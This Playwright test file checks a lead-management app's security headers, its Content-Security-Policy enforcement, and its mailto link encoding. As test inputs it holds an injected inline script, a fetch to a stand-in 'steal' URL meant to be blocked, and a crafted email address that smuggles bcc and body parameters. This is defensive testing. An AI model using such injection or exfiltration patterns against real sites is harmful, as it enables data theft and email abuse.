import { test, expect, type Page } from '@playwright/test';
import { createLead, getLead, newRep, signIn } from './helpers';

/** Collects every Content-Security-Policy violation the browser reports on the page. */
const watchCsp = async (page: Page) => {
  await page.addInitScript(() => {
    (window as unknown as { __csp: string[] }).__csp = [];
    document.addEventListener('securitypolicyviolation', (e) => {
      (window as unknown as { __csp: string[] }).__csp.push(`${e.violatedDirective} blocked ${e.blockedURI || 'inline'}`);
    });
  });
  return () => page.evaluate(() => (window as unknown as { __csp: string[] }).__csp);
};

test.describe('browser security headers and policy', () => {
  test('the app is served with the production security headers', async ({ page }) => {
    const res = await page.goto('/login');
    const h = res!.headers();
    expect(h['x-frame-options']).toBe('DENY');
    expect(h['x-content-type-options']).toBe('nosniff');
    expect(h['referrer-policy']).toBe('strict-origin-when-cross-origin');
    expect(h['permissions-policy']).toContain('camera=()');
    const csp = h['content-security-policy'];
    expect(csp).toContain("script-src 'self'");
    expect(csp).toContain("frame-ancestors 'none'");
    expect(csp).toContain("object-src 'none'");
    expect(csp).not.toMatch(/script-src[^;]*'unsafe-(inline|eval)'/);
  });

  test('the policy is really enforced: injected inline script and calls to other sites are blocked', async ({ page }) => {
    const violations = await watchCsp(page);
    await page.goto('/login');
    const ran = await page.evaluate(() => {
      (window as unknown as { __pwned?: boolean }).__pwned = false;
      const s = document.createElement('script');
      s.textContent = 'window.__pwned = true';
      document.head.appendChild(s);
      return (window as unknown as { __pwned?: boolean }).__pwned;
    });
    expect(ran).toBe(false);
    const reached = await page.evaluate(() => fetch('https://example.com/steal', { mode: 'no-cors' }).then(() => true, () => false));
    expect(reached).toBe(false);
    const seen = await violations();
    expect(seen.some((v) => v.startsWith('script-src'))).toBe(true);
    expect(seen.some((v) => v.startsWith('connect-src') && v.includes('example.com'))).toBe(true);
  });

  test('the real app breaks no rule of its own policy across its main screens', async ({ page, request }) => {
    const rep = await newRep(request);
    const lead = await createLead(request, rep.token);
    const violations = await watchCsp(page);
    await signIn(page, rep);
    for (const path of ['/', '/leads', `/leads/${lead._id}`, '/tasks', '/copilot', '/trash']) {
      await page.goto(path);
      await page.waitForLoadState('networkidle');
    }
    await page.getByRole('button', { name: /Dark Mode|Light Mode/ }).click();
    // The Google Fonts stylesheet is allowed by the policy; if the sandbox cannot reach it that is a network error, not a violation.
    expect(await violations()).toEqual([]);
  });

  test('a lead address cannot smuggle extra recipients or text into the mail link', async ({ page, request }) => {
    const rep = await newRep(request);
    const nasty = `x${Date.now().toString(36)}?bcc=a&body=hi@attacker.test`;
    const lead = await createLead(request, rep.token, { email: nasty });
    const stored = (await getLead(request, rep.token, lead._id)).body.data.email as string;
    expect(stored).toContain('?bcc=a'); // the server accepts this address, so the page has to cope with it
    await signIn(page, rep);
    await page.goto(`/leads/${lead._id}`);
    const href = await page.locator('a[href^="mailto:"]').first().getAttribute('href');
    expect(href).toBe(`mailto:${encodeURIComponent(stored)}`);
    expect(href).not.toContain('?');
    expect(href).not.toContain('&');
  });
});
